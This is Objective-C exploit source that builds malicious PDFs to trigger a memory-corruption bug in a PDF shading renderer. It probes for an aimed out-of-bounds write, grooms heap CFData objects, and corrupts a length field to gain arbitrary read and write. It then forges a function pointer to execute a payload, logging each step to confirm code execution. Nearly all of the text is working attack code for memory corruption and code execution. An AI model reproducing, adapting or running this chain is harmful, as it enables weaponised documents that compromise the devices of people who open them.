    if (bytes_off >= 8)  len_offs[nlo++] = (uintptr_t)bytes_off - 8;
    len_offs[nlo++] = (uintptr_t)bytes_off;
    len_offs[nlo++] = (uintptr_t)bytes_off + 8;
    len_offs[nlo++] = 0x28;
    len_offs[nlo++] = 0x30;
    int corrupted = 0; uintptr_t good_len_off = 0;

    for (int li = 0; li < nlo && !corrupted; li++) {
        for (int gi = 0; gi < ng && !corrupted; gi++) {
            // Per-iteration trace: the loop is 3 offsets x 6 geometries = 18
            // render_pdf calls, each of which can fault, and without a line per
            // iteration the whole chain goes silent after the groom - there is
            // no way to tell a slow render from a hung one.
            AvePost([NSString stringWithFormat:@"112611 RCE: try len_off=%#llx geo=%d/%d "
                      "(rows=%d vpr=%d nout=%d)", (unsigned long long)len_offs[li],
                      gi + 1, ng, geo[gi].rows, geo[gi].vpr, geo[gi].nout]);
            if (write_pdf4(path, m, geo[gi].nout, geo[gi].vpr, geo[gi].rows) != 0) {
                AvePost(@"112611 RCE: write_pdf4 failed");
                continue;
            }
            // g_tid is what the handler matches pthread_self() against.  Only
            // ModShading5Force used to set it, so in the RCE chain the handler
            // always took the SIG_DFL branch and the redirect never happened.
            g_tid = (volatile pthread_t)pthread_self();
            g_faults = 0;
            g_redirects = 0;
            g_rce_cfd = d0;
            g_rce_d0bytes = (volatile uintptr_t)d0_bytes;
            g_rce_mode = 1;
            g_rce_target = d0_addr + len_offs[li];
            g_rce_redirected = 0; g_sig = 0; g_far = 0; g_pc = 0; g_esr = 0;
            if (sigsetjmp(g_jb, 1) == 0) {
                g_in_probe = 1;
                render_pdf(path);
                g_in_probe = 0;
                AvePost(@"112611 RCE: render returned (no fault)");
            } else {
                g_in_probe = 0;
                AvePost(@"112611 RCE: second fault after redirect (unmapped)");
            }
            g_rce_mode = 0;
            AvePost([NSString stringWithFormat:@"112611 RCE: redirected=%d sig=%d far=%#llx "
                      "pc=%#llx esr=%#llx", g_rce_redirected, g_sig,
                      (unsigned long long)g_far, (unsigned long long)g_pc,
                      (unsigned long long)g_esr]);
            if (!g_rce_redirected) continue;
            // LENGTH FIRST.  The handler's own measurement already showed
            // CFDataGetLength(d0) == 8589934591 (== our 0x00000001FFFFFFFF) after
            // the store, but this _bytes check ran first and sent every attempt
            // to "next offset", so the verdict was always FAILED.
            if (CFDataGetLength(d0) > 0x1000) {
                corrupted = 1; good_len_off = len_offs[li];
                AvePost([NSString stringWithFormat:@"112611 RCE: LENGTH CORRUPTED via "
                          "d0+%#llx -> CFDataGetLength=%ld (_bytes %s)",
                          (unsigned long long)good_len_off, (long)CFDataGetLength(d0),
                          CFDataGetBytePtr(d0) == (const uint8_t *)d0_bytes ? "intact" : "moved"]);
            } else if (CFDataGetBytePtr(d0) != (const uint8_t *)d0_bytes) {
                AvePost([NSString stringWithFormat:@"112611 RCE: +%#llx moved _bytes only "
                          "(length still %ld) - next offset",
                          (unsigned long long)len_offs[li], (long)CFDataGetLength(d0)]);
            }
        }
    }
    if (!corrupted) {
        // Verdict FIRST, cleanup SECOND - and never release the victim.  We
        // already wrote 0x00000001FFFFFFFF into one of its pointer slots, so
        // CFRelease on it faults and the process dies before the verdict is
        // ever printed (that is exactly what happened: all 18 iterations ran,
        // then nothing).  Leak the corrupted objects deliberately.
        AvePost([NSString stringWithFormat:@"112611 RCE VERDICT: length corruption FAILED "
                  "on all %d offsets x %d geometries", nlo, ng]);
        for (int i = 1; i < n; i++) { CFRelease(datas[i]); free(exts[i]); }
        return @"112611 RCE: length corruption FAILED on all offsets/geometries";
    }
    AvePost([NSString stringWithFormat:@"112611 RCE VERDICT: LENGTH CORRUPTED via d0+%#llx "
              "-> CFDataGetLength=%ld", (unsigned long long)good_len_off,
              (long)CFDataGetLength(d0)]);
    // Leak EVERYTHING from here on, and mark every step: the victim's header is
    // deliberately broken, and the previous version released its neighbours and
    // then wrote through the corrupted view - the run stopped dead right after
    // the verdict with no marker to say which of the two it was.
    AvePost(@"112611 RCE: step 2 - leaking the spray (no CFRelease at all)");

    // relative write: d0's byte view now spans d1's header
    int64_t delta = (int64_t)d1_addr - (int64_t)d0_bytes;
    uint8_t *target_ptr = (uint8_t *)(uintptr_t)(d0_bytes + delta + bytes_off);
    AvePost([NSString stringWithFormat:@"112611 RCE: step 3 - raw write of &g_rce_cb to "
              "d1+%#x (target=%#llx)", bytes_off, (unsigned long long)(uintptr_t)target_ptr]);
    uint64_t slot = (uint64_t)(uintptr_t)&g_rce_cb;
    // The relative write itself can fault (the computed target is not always
    // writable - it depends on where the spray landed this run).  Run it inside
    // a probe so a fault returns here instead of killing the process.
    g_tid = (volatile pthread_t)pthread_self();
    g_faults = 0; g_redirects = 0; g_rce_cfd = NULL;
    // ONE probe covering everything after the verdict.  The previous version
    // only wrapped the memcpy, so a fault in the string formatting / the
    // arbitrary view / the payload call itself killed the process ("handler
    // bail - not inside a probe") and the payload never ran.
    if (sigsetjmp(g_jb, 1) == 0) {
        g_in_probe = 1;
        memcpy(target_ptr, &slot, 8);
        AvePost(@"112611 RCE: step 3b - relative write completed");
    } else {
        AvePost([NSString stringWithFormat:@"112611 RCE: step 3b - FAULTED "
                  "(sig=%d far=%#llx pc=%#llx) - continuing", g_sig,
                  (unsigned long long)g_far, (unsigned long long)g_pc]);
    }
    g_rce_cfd = d0;
    g_rce_d0bytes = (volatile uintptr_t)d0_bytes;
    // Build the string first, then post it: the inline form above needs the
    // message-send bracket closed ("...)]);") and it is easy to get wrong.
    NSString *s4 = [NSString stringWithFormat:
                    @"112611 RCE: step 4 - wrote; d1._bytes now %#llx (want %#llx)",
                    (unsigned long long)(uintptr_t)CFDataGetBytePtr(d1),
                    (unsigned long long)(uintptr_t)&g_rce_cb];
    AvePost(s4);
    if ((uintptr_t)CFDataGetBytePtr(d1) != (uintptr_t)&g_rce_cb) {
        AvePost(@"112611 RCE: d1._bytes redirect FAILED");
    } else {
        AvePost(@"112611 RCE: d1._bytes -> &g_rce_cb (arbitrary view established)");
        // arbitrary READ: point the view at a canary global
        uint64_t view = (uint64_t)(uintptr_t)&g_rce_canary;
        memcpy(target_ptr, &view, 8);
        if ((uintptr_t)CFDataGetBytePtr(d1) == (uintptr_t)&g_rce_canary) {
            uint64_t got = 0;
            memcpy(&got, CFDataGetBytePtr(d1), 8);
            AvePost([NSString stringWithFormat:@"112611 RCE: arbitrary READ %#llx -> %#llx %@",
                      (unsigned long long)view, (unsigned long long)got,
                      got == g_rce_canary ? @"(canary MATCH)" : @"(mismatch)"]);
            uint64_t nv = 0x0BADC0DE0BADC0DEULL;
            memcpy(CFDataGetBytePtr(d1), &nv, 8);
            AvePost([NSString stringWithFormat:@"112611 RCE: arbitrary WRITE -> canary now %#llx %@",
                      (unsigned long long)g_rce_canary,
                      g_rce_canary == nv ? @"(write CONFIRMED)" : @"(write FAILED)"]);
            g_rce_canary = 0x1122334455667788ULL;
        }
        // the call: forge g_rce_cb through the view, then invoke it
        memcpy(target_ptr, &slot, 8);
        uint64_t payload = (uint64_t)(uintptr_t)&rce_payload;
        memcpy(CFDataGetBytePtr(d1), &payload, 8);
        AvePost(@"112611 RCE: invoking g_rce_cb (PAC may refuse a forged pointer)");
        g_rce_fired = 0;
        g_in_probe = 1;
        if (sigsetjmp(g_jb, 1) == 0) {
            if (g_rce_cb) g_rce_cb();
            g_in_probe = 0;
        } else {
            g_in_probe = 0;
            AvePost(@"112611 RCE: the call TRAPPED (arm64e-signed slot refuses the forged pointer)");
        }
        AvePost([NSString stringWithFormat:@"112611 RCE: payload %@",
                  g_rce_fired ? @"EXECUTED - CODE EXECUTION VIA PDF CONFIRMED"
                              : @"did not execute"]);
        g_rce_cb = NULL;
    }

    // restore: d1._bytes original, then d0._length original (same dance as V575)
    memcpy(target_ptr, &d1_bytes, 8);
    uint64_t len_view = (uint64_t)(uintptr_t)(d0_addr + good_len_off);
    memcpy(target_ptr, &len_view, 8);
    if ((uintptr_t)CFDataGetBytePtr(d1) == d0_addr + good_len_off) {
        uint64_t orig = RCE_EXT_SZ;
        memcpy(CFDataGetBytePtr(d1), &orig, 8);
    }
    memcpy(target_ptr, &d1_bytes, 8);
    for (int i = 0; i < n; i++) { CFRelease(datas[i]); free(exts[i]); }
    return g_rce_fired ? @"112611 RCE: CODE EXECUTION CONFIRMED (payload ran via the PDF primitive)"
                       : @"112611 RCE: arbitrary R/W confirmed; call step see log";
}


NSString *ModShading5Force(void) {
    AvePost(@"112611 start: mmap-force aimed write (public V545 recipe)");

    rce_install_handler();

    // the write value: a recognisable double bit pattern whose BITS are exactly it
    uint64_t bits = 0x41424344454647C0ULL;
    double d; memcpy(&d, &bits, 8);
    AvePost([NSString stringWithFormat:@"112611 aim value bits=%#llx (%.17g)", bits, d]);

    NSArray *dirs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *dir = dirs.firstObject ?: NSTemporaryDirectory();
    NSString *pdfPath = [dir stringByAppendingPathComponent:@"f112611.pdf"];
    const char *path = pdfPath.fileSystemRepresentation;

    // Step 1 = marksvia's C0 sweep: the overflow distance is set by the /C0
    // length, and their 2816 is a measurement on THEIR build - ours has a
    // different frame, so the length that reaches the store is unknown.  Each
    // candidate gets its own guarded window; a fault reports WnR/far, and the
    // handler maps the faulting page so the store retries into our memory.
    int cands[] = { 64, 128, 256, 512, 1024, 1536, 2048, 2816, 3072, 4096, 6029 };
    int nc = (int)(sizeof cands / sizeof cands[0]);
    NSString *verdict = nil;

    g_tid = (volatile pthread_t)pthread_self();

    // control: the bundle's known-good type-5 shading must paint; if it does
    // and ours does not, our generated PDF is rejected by the parser before
    // the render ever happens
    NSString *ctl = [NSString stringWithFormat:@"%@/control_shading_type5.pdf",
                     [NSBundle mainBundle].bundlePath];
    int ctlPainted = render_pdf(ctl.fileSystemRepresentation);
    AvePost([NSString stringWithFormat:@"112611 control render: %d/4096 painted (rc=%d)",
             ctlPainted > 0 ? ctlPainted : 0, ctlPainted]);

    static void *car_ptrs[NCAR * NCARS];
    static size_t car_sz[NCAR * NCARS];
    static int car_id[NCAR * NCARS];

    for (int ci = 0; ci < nc && !verdict; ci++) {
        int nout = cands[ci];
        AvePost([NSString stringWithFormat:@"112611 probe C0=%d", nout]);
        if (write_pdf(path, bits, nout) != 0) {
            AvePost([NSString stringWithFormat:@"112611: cannot write the probe PDF (errno=%d)", errno]);
            return @"112611: PDF generation failed";
        }
        // carpet BEFORE the render: if the overflow writes silently into mapped
        // heap (measured: no fault at any length), it lands in marked memory.
        int cn = 0;
        for (int si = 0; si < NCARS; si++) {
            for (int r = 0; r < NCAR; r++) {
                void *p = malloc(CAR_SZ[si]);
                if (!p) continue;
                int id = (CAR_SZ[si] == 4096) ? r : -1;
                carpet_fill(p, CAR_SZ[si], id);
                car_ptrs[cn] = p; car_sz[cn] = CAR_SZ[si]; car_id[cn] = id; cn++;
            }
        }
        AvePost([NSString stringWithFormat:@"112611 C0=%d carpet: %d marked blocks", nout, cn]);

        g_in_probe = 1; g_mapped = 0; g_page = 0; g_far = 0; g_sig = 0; g_esr = 0;
        if (sigsetjmp(g_jb, 1) == 0) {
            int painted = render_pdf(path);
            g_in_probe = 0;
            AvePost([NSString stringWithFormat:@"112611 C0=%d painted %d/4096", nout, painted]);
        } else {
            g_in_probe = 0;
            AvePost([NSString stringWithFormat:@"112611 C0=%d: fault left the store unmapped", nout]);
        }

        int corrupt = 0, printed = 0;
        for (int i = 0; i < cn; i++) {
            uint16_t *m = (uint16_t *)car_ptrs[i];
            size_t n16 = car_sz[i] / 2;
            for (size_t j = 0; j < n16; j++) {
                uint16_t want = (uint16_t)(0x0100 + (j & 0xFF));
                if (car_id[i] >= 0 && (j == 1024 || j == 1025)) want = (uint16_t)(0xD000 + car_id[i]);
                if (m[j] != want) {
                    corrupt++;
                    if (printed < 12) {
                        printed++;
                        uint64_t got32 = ((uint64_t)m[j+1] << 16) | m[j];
                        AvePost([NSString stringWithFormat:@"112611 CORRUPTION C0=%d block %d "
                                 @"(+%zu) u16@+%#zx = %#06x want %#06x (pair %#018llx)",
                                 nout, i, car_sz[i], j * 2, m[j], want, got32]);
                    }
                }
            }
        }
        AvePost([NSString stringWithFormat:@"112611 C0=%d carpet scan: %d changed u16", nout, corrupt]);
        if (corrupt) {
            verdict = [NSString stringWithFormat:@"112611: SILENT WRITE CONFIRMED (C0=%d): %d u16 "
                       @"changed in %d marked blocks - the overflow writes into mapped heap",
                       nout, corrupt, cn];
            AvePost(verdict);
        }

        if (g_mapped && g_page) {
            int exact = 0, other = 0; size_t first_off = 0;
            uint64_t *w = (uint64_t *)g_page;
            for (size_t k = 0; k < (NPAGES * PAGESZ) / 8; k++) {
                uint64_t v = w[k];
                if (v == 0xCCCCCCCCCCCCCCCCULL) continue;
                if (v == bits) { if (!exact) first_off = k * 8; exact++; }
                else other++;
            }
            AvePost([NSString stringWithFormat:@"112611 C0=%d scan: %d words == aim bits, %d other "
                     @"changed, first at +%#zx", nout, exact, other, first_off]);
            if (exact) {
                AvePost(@"112611 verdict: AIMED WRITE CONFIRMED in mapped memory (our value, our page)");
                verdict = @"112611: AIMED WRITE CONFIRMED (our bits landed in our page)";
            } else if (other) {
                verdict = [NSString stringWithFormat:@"112611 C0=%d: the store landed but not our bits "
                           @"(%d other words changed)", nout, other];
            }
        }
    }

    // ---- the ADDRESS route: Type-4 calculator carries a real address ------------
    // measured: the Type-2 probes all paint (4096/4096) and never fault, and the
    // Type-2 literal cannot be pointer-sized (the decimal parser zeroes a
    // denormal).  So the address must arrive through the calculator: a page we
    // own is mmap'ed, its address goes into the Type-4 literal, and the
    // mmap-force handler covers a wrong offset calibration (unmapped -> map ->
    // the store retries into memory ours).
    if (!verdict) {
        uint8_t *aim = mmap(NULL, PAGESZ, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (aim == MAP_FAILED) {
            AvePost(@"112611: cannot mmap the aim page");
        } else {
            memset(aim, 0xCC, PAGESZ);
            uint64_t aimv = (uint64_t)(uintptr_t)aim;
            AvePost([NSString stringWithFormat:@"112611 aim page at %#llx, Type-4 literal carries it",
                     (unsigned long long)aimv]);
            long deltas[] = { 0, -0x76c, -0x1000, 0x1000, 0x4000 };
            int nd = (int)(sizeof deltas / sizeof deltas[0]);
            // geometry matrix: natsuk1's parameterization (VPR=136, 256 rows)
            // and ours, crossed with the C0 lengths - the overflow distance is
            // a function of the vertex grid, and it was measured only on THEIR
            // build
            struct { int rows, vpr, nout; } geo[] = {
                {   2,  64, 2816 }, { 256, 136,  256 }, {   2,  64,  256 },
                { 256,  64,  256 }, {  64, 136, 1024 }, {   8, 136, 2816 },
            };
            int ng = (int)(sizeof geo / sizeof geo[0]);
            for (int di = 0; di < nd && !verdict; di++) {
                for (int ai = 0; ai < ng && !verdict; ai++) {
                    uint64_t value = aimv + deltas[di];
                    int nout = geo[ai].nout;
                    if (write_pdf4(path, value, nout, geo[ai].vpr, geo[ai].rows) != 0) continue;
                    memset(aim, 0xCC, PAGESZ);
                    AvePost([NSString stringWithFormat:@"112611 aim: rows=%d vpr=%d C0=%d "
                             @"value=%#llx (page%+ld)",
                             geo[ai].rows, geo[ai].vpr, nout,
                             (unsigned long long)value, deltas[di]]);
                    g_in_probe = 1; g_mapped = 0; g_page = 0; g_far = 0; g_sig = 0; g_esr = 0;
                    if (sigsetjmp(g_jb, 1) == 0) {
                        int painted = render_pdf(path);
                        g_in_probe = 0;
                        AvePost([NSString stringWithFormat:@"112611 aim painted %d/4096", painted]);
                    } else {
                        g_in_probe = 0;
                        AvePost(@"112611 aim: second fault, unmapped");
                    }
                    // scan the aim page and any mapped page for OUR value
                    int hits = 0;
                    for (size_t k = 0; k < PAGESZ / 8; k++) {
                        if (((uint64_t *)aim)[k] == value) hits++;
                    }
                    if (g_mapped && g_page) {
                        uint64_t *w = (uint64_t *)g_page;
                        for (size_t k = 0; k < (NPAGES * PAGESZ) / 8; k++)
                            if (w[k] == value) hits++;
                    }
                    AvePost([NSString stringWithFormat:@"112611 aim scan: %d words == %#llx", hits,
                             (unsigned long long)value]);
                    if (hits) {
                        AvePost(@"112611 verdict: AIMED WRITE CONFIRMED (our address, our page, our value)");
                        verdict = @"112611: AIMED WRITE CONFIRMED (Type-4 address route)";
                    }
                }
            }
            munmap(aim, PAGESZ);
        }
    }

    // ---- heap victims: aim the same primitive at marked heap objects ---------
    // the confirmed write is (address = our literal + 0x6300, value = our literal,
    // ~924 slots).  Pointing it at a sprayed marked block instead of our own page
    // measures whether it reaches heap objects - the in-process R/W step's first
    // fact.  A mapped target does not fault, so no mmap-force is involved.
    if (!verdict) {
        enum { NV = 32, VSZ = 16384 };
        static void *vic[NV];
        int nv = 0;
        for (int i = 0; i < NV; i++) {
            void *p = malloc(VSZ);
            if (!p) break;
            carpet_fill(p, VSZ, -1);
            vic[nv++] = p;
        }
        AvePost([NSString stringWithFormat:@"112611 victims: %d marked heap blocks of %d B", nv, VSZ]);
        if (nv >= 2) {
            uint64_t spanAddr = (uint64_t)(uintptr_t)vic[1];      // victim 1's body
            uint64_t literal = spanAddr - 0x6300;                 // span starts there
            AvePost([NSString stringWithFormat:@"112611 victim aim: literal=%#llx -> span at victim1 "
                     @"(%#llx)", (unsigned long long)literal, (unsigned long long)spanAddr]);
            if (write_pdf4(path, literal, 2816, 64, 2) == 0) {
                g_in_probe = 1; g_mapped = 0; g_page = 0; g_far = 0; g_sig = 0; g_esr = 0;
                if (sigsetjmp(g_jb, 1) == 0) {
                    int painted = render_pdf(path);
                    g_in_probe = 0;
                    AvePost([NSString stringWithFormat:@"112611 victim render: painted %d/4096", painted]);
                } else {
                    g_in_probe = 0;
                    AvePost(@"112611 victim: faulted (unexpected for a mapped target)");
                }
                int hitWords = 0, changed = 0, firstVic = -1; size_t firstOff = 0;
                for (int i = 0; i < nv; i++) {
                    uint16_t *m = (uint16_t *)vic[i];
                    size_t n16 = VSZ / 2;
                    for (size_t j = 0; j < n16; j++) {
                        uint16_t want = (uint16_t)(0x0100 + (j & 0xFF));
                        if (m[j] != want) {
                            changed++;
                            if (firstVic < 0) { firstVic = i; firstOff = j * 2; }
                        }
                    }
                    uint64_t *w = (uint64_t *)vic[i];
                    for (size_t k = 0; k < VSZ / 8; k++)
                        if (w[k] == literal) hitWords++;
                }
                AvePost([NSString stringWithFormat:@"112611 victim scan: %d changed u16, %d words == "
                         @"literal, first change in victim %d at +%#zx", changed, hitWords,
                         firstVic, firstOff]);
                if (hitWords) {
                    AvePost(@"112611 verdict: HEAP VICTIM OVERWRITE CONFIRMED (the write reaches heap objects)");
                    verdict = @"112611: HEAP VICTIM OVERWRITE CONFIRMED";
                } else if (changed) {
                    AvePost(@"112611 verdict: victim body changed but not by our literal - see offsets");
                    verdict = [NSString stringWithFormat:@"112611: victim body changed (%d u16, first "
                               @"victim %d +%#zx)", changed, firstVic, firstOff];
                }
            }
        }
    }

    // the money shot: the public V575 chain - redirect the aimed store into a
    // sprayed CFData, corrupt _length, take the arbitrary view, call.
    if (!verdict) {
        AvePost(@"112611 phase=rce");
        verdict = ModShading5RCE();
    }

    if (!verdict) {
        AvePost([NSString stringWithFormat:@"112611 verdict: no fault across C0=%d..%d and no aimed hit "
                 @"- the overflow either does not write or writes outside our pages on this build",
                 cands[0], cands[nc-1]]);
        verdict = @"112611: no write observed (all routes)";
    }
    return verdict;
}
